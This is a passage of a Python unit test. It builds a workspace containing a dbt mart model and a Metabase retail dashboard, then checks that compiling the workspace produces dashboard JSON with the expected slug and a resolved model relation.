    ws = WorkspaceDoc(
        system=SystemSpec(name="ws_test"),
        resources=[
            ResourceDoc(
                kind="dbt_model",
                version=1,
                metadata=DocMetadata(name="mart_sales"),
                spec={"layer": "mart", "sql": "SELECT 1 as id"}
            ),
            ResourceDoc(
                kind="bi_dashboard",
                version=1,
                metadata=DocMetadata(name="retail_dashboard"),
                spec={
                    "engine": "metabase",
                    "title": "Bán Lẻ",
                    "curated_models": [{"name": "Sales", "ref": "mart_sales"}],
                    "tabs": [
                        {
                            "name": "Tab1",
                            "cards": [{"name": "C1", "display": "scalar", "query": "SELECT 1"}]
                        }
                    ]
                }
            )
        ]
    )
    compiled = compile_workspace(ws)
    assert "bi/dashboards/retail_dashboard.json" in compiled
    dash_json = json.loads(compiled["bi/dashboards/retail_dashboard.json"])
    assert dash_json["slug"] == "retail_dashboard"
    assert dash_json["curated_models"][0]["target_relation"] == "mart.mart_sales"

